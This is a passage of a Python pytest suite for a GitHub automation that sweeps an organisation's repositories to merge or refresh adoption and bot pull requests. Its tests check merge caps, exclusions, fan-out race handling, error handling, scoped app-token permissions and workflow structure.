    assert [(t["repo"], t["action"]) for t in todo] == [("chart", "merge"), ("yadgar", "refresh")]
    assert by["store"]["reason"].startswith("M4")


def test_every_exclusion_is_a_report_row_with_its_reason_though_never_listed():
    """YAADGAAR 467. The listing is public-only, so an excluded private repository
    is never listed; its row comes from classes.json, not from a private read."""
    shipped = classes()["sweep"]["exclude"]
    data = estate("store-45")
    listed = [m["name"] for m in data[f"orgs/{OWNER}/repos?type=public&per_page=100&page=1"]]
    assert not set(shipped) & set(listed)
    rows, _ = sweep.sweep(Fake(data), OWNER, classes(), NOW)
    got = {r["repo"]: r["reason"] for r in rows if r["repo"] in shipped}
    assert got == {name: f"R2: excluded: {why}" for name, why in shipped.items()}
    assert all(r["action"] == "skip" for r in rows if r["repo"] in shipped)
    assert "R2: excluded: Private" in sweep.report(rows, True)


def test_a_listed_excluded_repository_is_one_row_and_never_read():
    data = estate("store-45")
    rows, todo = sweep.sweep(Fake(data), OWNER, classes(exclude={"store": "a reason"}), NOW)
    assert [r for r in rows if r["repo"] == "store"] == [
        {"repo": "store", "n": 0, "action": "skip", "reason": "R2: excluded: a reason"}]
    assert todo == []


def test_a_listed_exempt_repository_is_one_row_with_its_reason():
    data = estate("store-45")
    listing = data[f"orgs/{OWNER}/repos?type=public&per_page=100&page=1"]
    [producer] = [m for m in listing if m["name"] == "actions"]
    producer["topics"] = ["yadgar-class-base"]  # listed as a consumer, so exempt must catch it
    rows, _ = sweep.sweep(Fake(data), OWNER, classes(), NOW)
    assert [r for r in rows if r["repo"] == "actions"] == [
        {"repo": "actions", "n": 0, "action": "skip",
         "reason": f"R2: exempt: {classes()['exempt']['actions']}"}]


def test_the_merge_cap_is_respected_at_zero_and_two():
    data = estate("store-45", "chart-75")
    assert sweep.sweep(Fake(data), OWNER, classes(max_merges=0), NOW)[1] == []
    assert len(sweep.sweep(Fake(data), OWNER, classes(max_merges=2), NOW)[1]) == 2


def test_a_running_fan_out_stops_the_sweep():
    data = estate("store-45")
    data[f"repos/{OWNER}/actions/actions/workflows/fan-out.yaml/runs?status=queued"] = {"total_count": 1}
    rows, todo = sweep.sweep(Fake(data), OWNER, classes(), NOW)
    assert todo == [] and rows[0]["reason"] == "fan-out running"


@pytest.mark.parametrize("action, n", [("merge", 45), ("refresh", 98)])
def test_a_fan_out_running_at_act_time_writes_nothing(action, n):
    """YAADGAAR 470. `evaluate` saw no fan-out, but one may have started since."""
    case = merge_case() if action == "merge" else refresh_case()
    case.data[f"repos/{OWNER}/actions/actions/workflows/fan-out.yaml/runs?status=in_progress"] = {
        "total_count": 1}
    writes = []
    with pytest.raises(sweep.Skip, match="fan-out running"):
        sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, case.repo, n, case.head,
                  action, classes(), NOW)
    assert writes == []


def test_a_re_evaluation_that_errors_reds_the_act_leg():
    """YAADGAAR 469. An `error:` row is a read that failed, not a pull request
    that stopped qualifying: it must not pass as a Skip (which exits 0)."""
    case = merge_case()
    del case.data[f"{case.r}/pulls/45/commits?per_page=100"]
    writes = []
    with pytest.raises(Refusal, match="M1: the re-evaluation failed: error:") as raised:
        sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, "store", 45, case.head,
                  "merge", classes(), NOW)
    assert not isinstance(raised.value, sweep.Skip)
    assert writes == []


def test_the_merge_sends_squash_the_head_the_title_and_the_body():
    case = merge_case()
    writes = []
    done = sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, "store", 45, case.head,
                     "merge", classes(), NOW)
    assert done.startswith("merged yadgarhq/store#45")
    assert writes == [("merge", OWNER, "store", 45, {
        "merge_method": "squash", "sha": case.head,
        "commit_title": f"{case.pr['title']} (#45)", "commit_message": case.pr["body"]})]


@pytest.mark.parametrize("refusal", ["HTTP 405", "HTTP 409", "HTTP 422"])
def test_a_refused_merge_is_a_skip(refusal):
    case = merge_case()
    with pytest.raises(sweep.Skip, match="M2"):
        sweep.act(Fake(case.data), Fake(case.data, refuse_merge=refusal), OWNER, "store", 45,
                  case.head, "merge", classes(), NOW)


@pytest.mark.parametrize("denial", ["gh: Bad credentials (HTTP 401)",
                                    "gh: Resource not accessible by integration (HTTP 403)"])
def test_a_denied_merge_is_not_a_skip(denial):
    """A 401 or 403 is the write token misconfigured, not the pull request: it
    must red the `act` job, never pass as a Skip (which exits 0)."""
    case = merge_case()
    with pytest.raises(Refusal, match="M2") as raised:
        sweep.act(Fake(case.data), Fake(case.data, refuse_merge=denial), OWNER, "store", 45,
                  case.head, "merge", classes(), NOW)
    assert not isinstance(raised.value, sweep.Skip)


@pytest.mark.parametrize("failure", [
    "gh: Not Found (HTTP 404)",
    "gh: Server Error (HTTP 500)",
    "To get started with GitHub CLI, please run:  gh auth login",
    "gh: Pull Request is not mergeable",
])
def test_a_merge_failure_that_is_not_a_known_refusal_reds(failure):
    """YAADGAAR 469. Only 405, 409 and 422 are GitHub refusing this pull request.
    A 404 (the token cannot see the repository), no usable auth, or an error with
    no HTTP code is not a verdict on the pull request: it reds."""
    case = merge_case()
    with pytest.raises(Refusal, match="M2") as raised:
        sweep.act(Fake(case.data), Fake(case.data, refuse_merge=failure), OWNER, "store", 45,
                  case.head, "merge", classes(), NOW)
    assert not isinstance(raised.value, sweep.Skip)


def test_the_real_clients_403_text_is_read_as_a_denial(monkeypatch):
    """`gh api`'s own stderr, through `SweepGh._api`, not a string the fake builds."""
    case = merge_case()
    writer = sweep.SweepGh("token")
    denied = sweep.subprocess.CompletedProcess(
        [], 1, stdout="", stderr="gh: Resource not accessible by integration (HTTP 403)\n")
    monkeypatch.setattr(sweep.subprocess, "run", lambda *a, **k: denied)
    with pytest.raises(Refusal, match="M2: the merge call was denied") as raised:
        sweep.act(Fake(case.data), writer, OWNER, "store", 45, case.head, "merge", classes(), NOW)
    assert not isinstance(raised.value, sweep.Skip)


def test_a_denied_merge_reds_the_act_run(tmp_path, monkeypatch, capsys):
    case = merge_case()
    monkeypatch.setenv("EVENT", "schedule")
    monkeypatch.setenv("REF", "refs/heads/main")
    monkeypatch.setenv("SWEEP_WRITE_TOKEN", "token")
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(tmp_path / "summary"))
    armed = classes(live=True)
    monkeypatch.setattr(sweep, "load", lambda text: armed)
    clients = iter([Fake(case.data), Fake(case.data, refuse_merge="gh: Forbidden (HTTP 403)")])
    monkeypatch.setattr(sweep, "SweepGh", lambda token: next(clients))
    monkeypatch.setattr(sweep, "now_utc", lambda: NOW)
    code = sweep.main(["act", "--owner", OWNER, "--repo", "store", "--n", "45",
                       "--head", case.head, "--action", "merge"])
    assert code == 1
    assert "::error::M2" in capsys.readouterr().err


def test_the_act_job_re_evaluates_and_writes_nothing_when_that_fails():
    case = merge_case()
    case.check("ci / passed").update(conclusion="failure")
    writes = []
    with pytest.raises(sweep.Skip, match="M1"):
        sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, "store", 45, case.head,
                  "merge", classes(), NOW)
    assert writes == []


def test_the_act_job_refuses_a_head_that_moved():
    case = merge_case()
    writes = []
    with pytest.raises(sweep.Skip, match="M1"):
        sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, "store", 45, "a" * 40,
                  "merge", classes(), NOW)
    assert writes == []


# --------------------------------------------------------------------------
# the refresh
# --------------------------------------------------------------------------


def refresh_case():
    return Case("yadgar-98")


def test_a_refresh_is_one_rewrite_onto_the_tip_with_the_same_file():
    """YAADGAAR 466: no reset to the tip first. Head == base closes the pull request."""
    case = refresh_case()
    writes = []
    sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, "yadgar", 98, case.head,
              "refresh", classes(), NOW)
    assert writes == [
        ("rewrite", OWNER, "yadgar", "actions-adopt", case.tip, ".pre-commit-config.yaml",
         case.text(case.head), case.pr["title"], True, case.head),
    ]
    assert case.tip != case.head


def test_a_foreign_commit_is_never_reset():
    case = refresh_case()
    case.commit["author"].update(id=12345, type="User")
    writes = []
    with pytest.raises(sweep.Skip):
        sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, "yadgar", 98, case.head,
                  "refresh", classes(), NOW)
    assert writes == []


def test_a_base_that_changed_the_config_is_not_refreshed():
    case = refresh_case()
    case.set_text(case.tip, case.text(case.tip) + "# moved on\n")
    got = skipped(case, "behind, and the base changed")
    assert "refresh" not in got["action"]


def test_a_branch_that_moved_is_not_reset():
    case = refresh_case()
    case.data[f"{case.r}/git/ref/heads/actions-adopt"]["object"]["sha"] = "d" * 40
    writes = []
    with pytest.raises(sweep.Skip, match="moved"):
        sweep.act(Fake(case.data, writes), Fake(case.data, writes), OWNER, "yadgar", 98, case.head,
                  "refresh", classes(), NOW)
    assert writes == []


def test_a_ref_moved_under_the_swap_is_a_skip_that_keeps_the_leg_green(tmp_path, monkeypatch):
    """YAADGAAR 470. The compare-and-swap refused because the fan-out moved the
    branch after the read: that is the fan-out's newer commit winning, not a fault."""
    case = refresh_case()

    class Raced(Fake):
        def rewrite_branch(self, *args, **kwargs):
            raise fan_out.RefMoved("`actions-adopt` moved under the swap")

    armed_act(tmp_path, monkeypatch, case, Raced)
    code = sweep.main(["act", "--owner", OWNER, "--repo", "yadgar", "--n", "98",
                       "--head", case.head, "--action", "refresh"])
    assert code == 0
    assert "skipped yadgarhq/yadgar#98" in (tmp_path / "summary").read_text()


def test_an_act_leg_with_no_write_token_reds_before_any_call(tmp_path, monkeypatch, capsys):
    case = merge_case()
    armed_act(tmp_path, monkeypatch, case, Fake)
    monkeypatch.setenv("SWEEP_WRITE_TOKEN", "")
    monkeypatch.setattr(sweep, "SweepGh", lambda token: pytest.fail("no client may be built"))
    code = sweep.main(["act", "--owner", OWNER, "--repo", "store", "--n", "45",
                       "--head", case.head, "--action", "merge"])
    assert code == 1
    assert "SWEEP_WRITE_TOKEN" in capsys.readouterr().err


def armed_act(tmp_path, monkeypatch, case, writer_class):
    monkeypatch.setenv("EVENT", "schedule")
    monkeypatch.setenv("REF", "refs/heads/main")
    monkeypatch.setenv("SWEEP_WRITE_TOKEN", "token")
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(tmp_path / "summary"))
    armed = classes(live=True)
    monkeypatch.setattr(sweep, "load", lambda text: armed)
    clients = iter([Fake(case.data), writer_class(case.data)])
    monkeypatch.setattr(sweep, "SweepGh", lambda token: next(clients))
    monkeypatch.setattr(sweep, "now_utc", lambda: NOW)


def test_the_refresh_cap_counts_todays_force_pushes():
    case = refresh_case()
    for hour in (1, 5, 9):
        case.timeline.append({"event": "head_ref_force_pushed", "actor": {"id": BOT},
                              "created_at": f"2026-10-30T0{hour}:00:00Z"})
    skipped(case, "behind, and the refresh cap")
    case.timeline.pop()
    assert case.judge()["action"] == "refresh"


def test_a_behind_pull_request_is_never_merged():
    case = refresh_case()
    assert case.judge(classes(max_refreshes_per_pr_per_day=0))["action"] == "skip"


def test_rewrite_branch_refuses_any_other_branch_before_any_call():
    gh = sweep.SweepGh("token")
    calls = []
    gh._api = lambda *a, **k: calls.append(a)
    with pytest.raises(Refusal):
        gh.rewrite_branch(OWNER, "yadgar", "main", "a" * 40, ".pre-commit-config.yaml", "x",
                          "m", True)
    assert calls == []


def test_the_sweeper_writes_through_the_fan_outs_one_helper():
    assert sweep.SweepGh.rewrite_branch is fan_out.Gh.rewrite_branch
    assert not hasattr(sweep.SweepGh, "reset_ref") and not hasattr(sweep.SweepGh, "put_file")
    assert (sweep.BOT_ID, sweep.WEB_FLOW_ID) == (fan_out.BOT_ID, fan_out.WEB_FLOW_ID) \
        == (BOT, WEB_FLOW)


def test_the_real_client_merges_with_exactly_the_four_fields(monkeypatch):
    gh = sweep.SweepGh("token")
    calls = []
    gh._api = lambda *a, **k: calls.append((a, k))
    gh.merge_pr(OWNER, "store", 45, "a" * 40, "t (#45)", "b")
    assert calls == [(("-X", "PUT", "repos/yadgarhq/store/pulls/45/merge"), {"payload": {
        "merge_method": "squash", "sha": "a" * 40, "commit_title": "t (#45)", "commit_message": "b"}})]


# --------------------------------------------------------------------------
# classes.json
# --------------------------------------------------------------------------


def test_the_sweep_ships_armed_with_the_half_hour_soak():
    """ADR-1068: Max ruled the soak at 0.5 h on 2026-10-29, and armed the
    sweeper on 2026-10-29 after a dry run passed all 19 adoption pull requests
    (yaadgaar 465). Rollback is a pull request that sets `live` back to false
    and changes this assertion with it. Max raised the cap from 1 to 10 merges
    per run on 2026-10-29, after the first live merge (argocd#189) proved out."""
    shipped = sweep.load(CLASSES_TEXT)["sweep"]
    assert shipped["live"] is True
    assert shipped["soak_hours"] == 0.5
    assert shipped["max_merges"] == 10
    assert shipped["max_refreshes_per_pr_per_day"] == 3
    # ADR-1106 soak parity: the bot soak ships equal to the adoption soak.
    assert shipped["bot_soak_hours"] == shipped["soak_hours"]


@pytest.mark.parametrize("change", [
    lambda s: s.update(live="true"),
    lambda s: s.update(live=1),
    lambda s: s.pop("live"),
    lambda s: s.update(extra=1),
    lambda s: s.update(soak_hours=-1),
    lambda s: s.update(soak_hours=True),
    lambda s: s.update(soak_hours="24"),
    lambda s: s.update(soak_hours="0.5"),
    lambda s: s.update(soak_hours=float("nan")),
    lambda s: s.update(soak_hours=float("inf")),
    lambda s: s.update(soak_hours=-0.5),
    lambda s: s.update(soak_hours=None),
    lambda s: s.update(max_merges=1.5),
    lambda s: s.update(max_refreshes_per_pr_per_day=0.5),
    lambda s: s.update(exclude={"docs": ""}),
    lambda s: s.update(exclude=["docs"]),
    lambda s: s.pop("bot_soak_hours"),
    lambda s: s.update(bot_soak_hours=-1),
    lambda s: s.update(bot_soak_hours=True),
    lambda s: s.update(bot_soak_hours="0.5"),
    lambda s: s.update(bot_soak_hours=float("nan")),
])
def test_a_malformed_sweep_block_is_refused(change):
    data = json.loads(CLASSES_TEXT)
    change(data["sweep"])
    with pytest.raises(Refusal):
        sweep.load(json.dumps(data))


@pytest.mark.parametrize("soak", [0, 0.5, 1, 24, 0.0])
def test_a_whole_or_fractional_soak_is_accepted(soak):
    data = json.loads(CLASSES_TEXT)
    data["sweep"]["soak_hours"] = soak
    assert sweep.load(json.dumps(data))["sweep"]["soak_hours"] == soak


def test_a_missing_sweep_block_is_refused():
    data = json.loads(CLASSES_TEXT)
    del data["sweep"]
    with pytest.raises(Refusal):
        sweep.load(json.dumps(data))


# --------------------------------------------------------------------------
# the command line, dry
# --------------------------------------------------------------------------


def outputs(path):
    return dict(line.split("=", 1) for line in path.read_text().splitlines())


def unarmed(tmp_path):
    """The shipped classes.json with `sweep.live` false: the shipped file is armed."""
    data = json.loads(CLASSES_TEXT)
    data["sweep"]["live"] = False
    path = tmp_path / "classes.json"
    path.write_text(json.dumps(data))
    return str(path)


def test_mode_is_dry_while_unarmed(tmp_path, monkeypatch):
    out = tmp_path / "out"
    for key, value in {"EVENT": "schedule", "REF": "refs/heads/main", "DRY_RUN": "",
                       "GITHUB_OUTPUT": str(out)}.items():
        monkeypatch.setenv(key, value)
    assert sweep.main(["mode", "--classes", unarmed(tmp_path)]) == 0
    assert outputs(out) == {"live": "false"}


def test_mode_is_live_on_the_shipped_file(tmp_path, monkeypatch):
    out = tmp_path / "out"
    for key, value in {"EVENT": "schedule", "REF": "refs/heads/main", "DRY_RUN": "",
                       "GITHUB_OUTPUT": str(out)}.items():
        monkeypatch.setenv(key, value)
    assert sweep.main(["mode", "--classes", str(REPO / "classes.json")]) == 0
    assert outputs(out) == {"live": "true"}


def test_a_dry_evaluate_plans_nothing_even_when_it_would_merge(tmp_path, monkeypatch):
    out, summary = tmp_path / "out", tmp_path / "summary"
    monkeypatch.setenv("GITHUB_OUTPUT", str(out))
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(summary))
    monkeypatch.setattr(sweep, "SweepGh", lambda token: Fake(estate("store-45")))
    monkeypatch.setattr(sweep, "now_utc", lambda: NOW)
    assert sweep.main(["evaluate", "--owner", OWNER, "--classes", str(REPO / "classes.json")]) == 0
    assert outputs(out) == {"plan": "[]"}
    assert "would merge" in summary.read_text()


def run_evaluate(tmp_path, monkeypatch, data, now=NOW):
    summary = tmp_path / "summary"
    monkeypatch.setenv("GITHUB_OUTPUT", str(tmp_path / "out"))
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(summary))
    monkeypatch.setattr(sweep, "SweepGh", lambda token: Fake(data))
    monkeypatch.setattr(sweep, "now_utc", lambda: now)
    code = sweep.main(["evaluate", "--owner", OWNER, "--classes", str(REPO / "classes.json")])
    return code, summary.read_text()


def test_a_read_that_fails_reds_the_evaluate_run(tmp_path, monkeypatch, capsys):
    """INFRA-GREEN GUARD. A 403 on every cross-repository read must not be a green run."""
    data = estate("store-45", "chart-75")
    del data["repos/yadgarhq/chart/pulls/75"]
    code, summary = run_evaluate(tmp_path, monkeypatch, data)
    assert code == 1
    assert "::error::1 rows could not be evaluated: chart" in capsys.readouterr().err
    assert "1 rows could not be evaluated: chart" in summary
    assert "| `store` |" in summary  # the table is still written


def test_an_exception_that_is_not_a_refusal_reds_the_evaluate_run(tmp_path, monkeypatch, capsys):
    """F1. Any exception inside evaluation, not only a Refusal, is an `error:` row
    that reds the run: a prefix narrowed to `error: Refusal` must fail here."""
    data = estate("store-45", "chart-75")

    class Broken(Fake):
        def get(self, path, fresh=False):
            if path == "repos/yadgarhq/chart/pulls/75":
                raise KeyError("head")
            return super().get(path, fresh)

    summary = tmp_path / "summary"
    monkeypatch.setenv("GITHUB_OUTPUT", str(tmp_path / "out"))
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(summary))
    monkeypatch.setattr(sweep, "SweepGh", lambda token: Broken(data))
    monkeypatch.setattr(sweep, "now_utc", lambda: NOW)
    code = sweep.main(["evaluate", "--owner", OWNER, "--classes", str(REPO / "classes.json")])
    assert code == 1
    assert "error: KeyError" in summary.read_text()
    assert "::error::1 rows could not be evaluated: chart" in capsys.readouterr().err


@pytest.mark.parametrize("code_letter", ["V1", "T5"])
def test_an_ordinary_skip_keeps_the_evaluate_run_green(tmp_path, monkeypatch, capsys, code_letter):
    case = merge_case()
    data = estate("store-45")
    now = NOW
    if code_letter == "V1":
        runs = data[f"{case.r}/commits/{case.head}/check-runs?per_page=100"]["check_runs"]
        [r for r in runs if r["name"] == "ci / passed"][0]["conclusion"] = "failure"
    else:
        now = datetime.datetime(2026, 10, 28, 10, 10, tzinfo=datetime.timezone.utc)
    code, summary = run_evaluate(tmp_path, monkeypatch, data, now)
    assert code == 0
    assert f"| skip | {code_letter}:" in summary
    assert "::error::" not in capsys.readouterr().err


@pytest.mark.parametrize("failure, message", [
    (Refusal("gh api git/refs: HTTP 500"), "gh api git/refs: HTTP 500"),
    (fan_out.Unverified("the new commit is not verified; no ref was moved"),
     "the new commit is not verified"),
])
def test_a_failed_rewrite_reds_the_act_run(tmp_path, monkeypatch, capsys, failure, message):
    """A failed rewrite is never a Skip (which exits 0). An unverified commit
    least of all: every later refresh would make another one."""
    case = refresh_case()
    writes = []

    class Broken(Fake):
        def rewrite_branch(self, *args, **kwargs):
            raise failure

    monkeypatch.setenv("EVENT", "schedule")
    monkeypatch.setenv("REF", "refs/heads/main")
    monkeypatch.setenv("SWEEP_WRITE_TOKEN", "token")
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(tmp_path / "summary"))
    armed = classes(live=True)
    monkeypatch.setattr(sweep, "load", lambda text: armed)
    clients = iter([Fake(case.data, writes), Broken(case.data, writes)])
    monkeypatch.setattr(sweep, "SweepGh", lambda token: next(clients))
    monkeypatch.setattr(sweep, "now_utc", lambda: NOW)
    code = sweep.main(["act", "--owner", OWNER, "--repo", "yadgar", "--n", "98",
                       "--head", case.head, "--action", "refresh"])
    assert code == 1
    assert writes == []
    assert f"::error::{message}" in capsys.readouterr().err


def test_live_flags_refuse_while_unarmed(tmp_path, monkeypatch):
    monkeypatch.setenv("EVENT", "schedule")
    monkeypatch.setenv("REF", "refs/heads/main")
    monkeypatch.setattr(sweep, "SweepGh", lambda token: pytest.fail("no client may be built"))
    classes = unarmed(tmp_path)
    assert sweep.main(["evaluate", "--owner", OWNER, "--live", "--classes", classes]) == 1
    assert sweep.main(["act", "--owner", OWNER, "--repo", "store", "--n", "45",
                       "--head", "a" * 40, "--action", "merge", "--classes", classes]) == 1


@pytest.mark.parametrize("name, code", [("store", 0), ("", 1), ("..", 1), ("a/b", 1), ("a b", 1)])
def test_a_leg_must_name_one_repository(name, code):
    assert sweep.main(["check-name", "--", name]) == code


# --------------------------------------------------------------------------
# structure: where a merge can come from, and what the workflow may hold
# --------------------------------------------------------------------------


def test_only_sweep_py_can_merge():
    assert not hasattr(fan_out.Gh, "merge_pr")
    holders = [p for p in [*(REPO / ".github" / "workflows").glob("*.y*ml"),
                           *(REPO / "scripts").glob("*.py")]
               if "/merge" in p.read_text() or "pr merge" in p.read_text()]
    assert holders == [SCRIPT]


def test_only_the_sweepers_bot_refresh_calls_update_branch():
    """ADR-1119 sanctions the sweeper's App update-branch for a BEHIND bot pull
    request, superseding ADR-0693 on that one point. It lives in `SweepGh` and
    nowhere else: the fan-out has none, and an adoption pull request is still
    refreshed by `rewrite_branch`, whose single commit K2 proves."""
    assert not hasattr(fan_out.Gh, "update_branch") and hasattr(sweep.SweepGh, "update_branch")
    holders = [p for p in [*(REPO / ".github" / "workflows").glob("*.y*ml"),
                           *(REPO / "scripts").glob("*.py")]
               if "/update-branch" in p.read_text() or "pr update-branch" in p.read_text()
               or "updatePullRequestBranch" in p.read_text()]
    assert holders == [SCRIPT]
    assert SCRIPT.read_text().count("/update-branch") == 1
    adoption = sweep.act.__code__.co_names
    assert "update_branch" not in adoption  # only `act_bot` calls it


def workflow():
    return yaml.safe_load(WORKFLOW.read_text())


def steps(job):
    return workflow()["jobs"][job]["steps"]


def mints(job):
    return [s for s in steps(job) if "create-github-app-token" in s.get("uses", "")]


def test_the_workflow_grants_no_write_at_the_top_or_on_a_job():
    """One exception: the follow-up job dispatches this workflow, and needs
    `actions: write` for that and nothing else (`contents: read` is its
    checkout of this repository, for `sweep.py follow-up`)."""
    wf = workflow()
    assert wf["permissions"] == {}
    for name, job in wf["jobs"].items():
        if name == "follow-up":
            assert job["permissions"] == {"actions": "write", "contents": "read"}
            continue
        assert all(level in ("read", "none") for level in job["permissions"].values())


def test_the_workflow_triggers_and_concurrency():
    wf = workflow()
    on = wf[True]  # YAML 1.1 reads `on:` as the boolean true
    assert on["schedule"] == [{"cron": "13,43 * * * *"}]
    assert on["workflow_dispatch"]["inputs"]["dry_run"]["default"] is True
    # The group is on `evaluate`, not the workflow: a waiting run holds nothing.
    assert "concurrency" not in wf
    assert wf["jobs"]["evaluate"]["concurrency"] == {"group": "sweep", "cancel-in-progress": False}


def test_the_evaluate_job_mints_nothing():
    assert mints("evaluate") == []


def test_every_write_mint_names_one_repository_and_only_contents_write():
    """An adoption leg (no `kind`) mints exactly what it always did."""
    found = [m for m in mints("act") if m["id"] == "app"]
    assert len(found) == 1
    assert found[0]["if"] == "${{ !matrix.kind && matrix.action != 'rerun' }}"
    with_ = found[0]["with"]
    assert with_["repositories"] == "${{ matrix.repo }}"
    assert {k: v for k, v in with_.items() if k.startswith("permission-")} == {
        "permission-contents": "write"}


def test_a_bot_leg_mints_for_one_repository_what_a_merge_needs():
    """ADR-1106. A dependabot pull request can change `.github/workflows/`, and
    an App may not merge that without `workflows: write`. The squash merge and
    the branch delete need `contents: write`. No `pull_requests: write`: the
    sweeper no longer comments. Only a leg whose kind is a known bot gets them."""
    assert [m["id"] for m in mints("act")] == ["app", "app-bot", "app-bot-refresh", "app-rerun"]
    [bot] = [m for m in mints("act") if m["id"] == "app-bot"]
    assert bot["if"] == ("${{ (matrix.kind == 'dependabot' || matrix.kind == 'repin'"
                         " || matrix.kind == 'rust' || matrix.kind == 'rust-release') && matrix.action == 'merge' }}")
    assert bot["with"]["repositories"] == "${{ matrix.repo }}"
    assert {k: v for k, v in bot["with"].items() if k.startswith("permission-")} == {
        "permission-contents": "write", "permission-workflows": "write"}
    names = [s.get("id") or s.get("name") for s in steps("act")]
    assert names.index("leg") < names.index("app-bot")
    [go] = [s for s in steps("act") if s.get("name") == "merge or refresh"]
    assert go["env"]["SWEEP_WRITE_TOKEN"] == (
        "${{ steps.app.outputs.token || steps.app-bot.outputs.token || steps.app-bot-refresh.outputs.token"
        " || steps.app-rerun.outputs.token }}")
    assert go["env"]["KIND"] == "${{ matrix.kind }}"
    assert '--kind "$KIND"' in go["run"]


def test_a_bot_refresh_leg_mints_for_one_repository_what_update_branch_needs():
    """ADR-1119. GitHub's permission table lists update-branch under `pull
    requests: write`, and its endpoint page asks an App for write on the head
    repository's contents too. `workflows: write` as for `app-bot`: the merge
    commit brings the base's `.github/workflows/` changes onto the branch, and
    GitHub refuses an App's push that changes a workflow without it
    (unmeasured for update-branch). Nothing else, one repository."""
    [mint] = [m for m in mints("act") if m["id"] == "app-bot-refresh"]
    assert mint["with"]["repositories"] == "${{ matrix.repo }}"
    assert {k: v for k, v in mint["with"].items() if k.startswith("permission-")} == {
        "permission-contents": "write", "permission-pull-requests": "write",
        "permission-workflows": "write"}
    names = [s.get("id") or s.get("name") for s in steps("act")]
    assert names.index("leg") < names.index("app-bot-refresh")


def test_the_act_job_runs_only_live_and_checks_the_name_before_the_mint():
    job = workflow()["jobs"]["act"]
    assert "needs.evaluate.outputs.live == 'true'" in job["if"]
    assert "needs.evaluate.outputs.plan != '[]'" in job["if"]
    names = [s.get("id") or s.get("name") for s in job["steps"]]
    assert names.index("leg") < names.index("app")


def test_every_checkout_drops_its_credentials():
    for job in workflow()["jobs"]:
        for step in steps(job):
            if "actions/checkout" in step.get("uses", ""):
                assert step["with"]["persist-credentials"] is False


def test_the_act_job_may_read_whether_a_fan_out_is_running():
    """YAADGAAR 470: `act` asks `fan_out_running` again, with GITHUB_TOKEN."""
    assert workflow()["jobs"]["act"]["permissions"].get("actions") == "read"


# --------------------------------------------------------------------------
# yaadgaar 468, ADR-1073: the fan-out dispatches this run, and it waits first
# --------------------------------------------------------------------------


@pytest.mark.parametrize("text, minutes", [("", 0), ("0", 0), ("7", 7), ("45", 45), ("60", 60)])
def test_the_wait_input_is_an_integer_from_zero_to_the_cap(text, minutes):
    assert sweep.MAX_WAIT_MINUTES == 60
    assert sweep.wait_minutes(text) == minutes


@pytest.mark.parametrize("text", ["61", "99", "100", "-1", "1.5", "5.0", "1e1", "abc", " 5", "5 ",
                                  "5\n", "07", "+5", "٣", "true"])
def test_a_wait_input_that_is_not_an_integer_in_range_is_refused(text):
    with pytest.raises(Refusal):
        sweep.wait_minutes(text)


def test_the_wait_ends_at_the_soak_plus_the_ci_margin():
    assert sweep.CI_MARGIN == datetime.timedelta(minutes=5)
    tagged = NOW - datetime.timedelta(minutes=3)
    # 30 min soak + 5 min margin, 3 min already gone: 32 min left.
    assert sweep.wait_seconds(tagged, 0.5, NOW, 45) == 32 * 60
    # The cap clamps it.
    assert sweep.wait_seconds(tagged, 0.5, NOW, 20) == 20 * 60
    # A soak already past waits nothing.
    assert sweep.wait_seconds(NOW - datetime.timedelta(hours=2), 0.5, NOW, 45) == 0
    # A cap of zero waits nothing, whatever the tag.
    assert sweep.wait_seconds(tagged, 0.5, NOW, 0) == 0
    # An unreadable tag waits the whole cap: later, never earlier.
    assert sweep.wait_seconds(None, 0.5, NOW, 45) == 45 * 60


class TagApi:
    """The four reads `newest_tag_time` makes, and nothing else."""

    def __init__(self, refs, broken=False):
        self.refs, self.broken, self.calls = refs, broken, []

    def get(self, path):
        self.calls.append(path)
        if self.broken:
            raise Refusal("gh api: HTTP 502")
        if path == f"repos/{OWNER}/actions/git/matching-refs/tags/v":
            return self.refs
        if path == f"repos/{OWNER}/actions/git/tags/{'b' * 40}":
            return {"object": {"type": "commit", "sha": "c" * 40}}
        if path == f"repos/{OWNER}/actions/commits/{'c' * 40}":
            return {"sha": "c" * 40, "commit": {"committer": {"date": "2026-10-30T11:57:00Z"}}}
        raise AssertionError(path)


def ref(name, kind, sha):
    return {"ref": f"refs/tags/{name}", "object": {"type": kind, "sha": sha}}


def test_the_newest_tag_is_the_semver_greatest_and_an_annotated_tag_is_followed():
    api = TagApi([ref("v1.9.0", "commit", "a" * 40), ref("v1.10.0", "tag", "b" * 40),
                  ref("v1", "commit", "d" * 40), ref("v2.0.0-rc1", "commit", "e" * 40)])
    assert sweep.newest_tag_time(api, OWNER) == NOW - datetime.timedelta(minutes=3)
    assert api.calls == [f"repos/{OWNER}/actions/git/matching-refs/tags/v",
                         f"repos/{OWNER}/actions/git/tags/{'b' * 40}",
                         f"repos/{OWNER}/actions/commits/{'c' * 40}"]


@pytest.mark.parametrize("refs", [[], [ref("v1", "commit", "d" * 40)], {"message": "Not Found"},
                                  [ref("v1.10.0", "blob", "b" * 40)], [{"ref": 5}]])
def test_a_tag_time_that_cannot_be_read_is_none(refs):
    assert sweep.newest_tag_time(TagApi(refs), OWNER) is None
    assert sweep.newest_tag_time(TagApi(refs, broken=True), OWNER) is None


def run_wait(monkeypatch, tmp_path, minutes, api):
    slept = []
    monkeypatch.setattr(sweep, "SweepGh", lambda token: api)
    monkeypatch.setattr(sweep, "now_utc", lambda: NOW)
    monkeypatch.setattr(sweep.time, "sleep", slept.append)
    monkeypatch.setenv("WAIT_MINUTES", minutes)
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(tmp_path / "summary"))
    return sweep.main(["wait", "--owner", OWNER]), slept


def test_the_wait_command_sleeps_until_the_soak_and_ci_should_be_done(monkeypatch, tmp_path):
    api = TagApi([ref("v1.10.0", "tag", "b" * 40)])
    code, slept = run_wait(monkeypatch, tmp_path, "45", api)
    assert (code, slept) == (0, [32 * 60])


def test_a_zero_wait_reads_nothing_and_sleeps_nothing(monkeypatch, tmp_path):
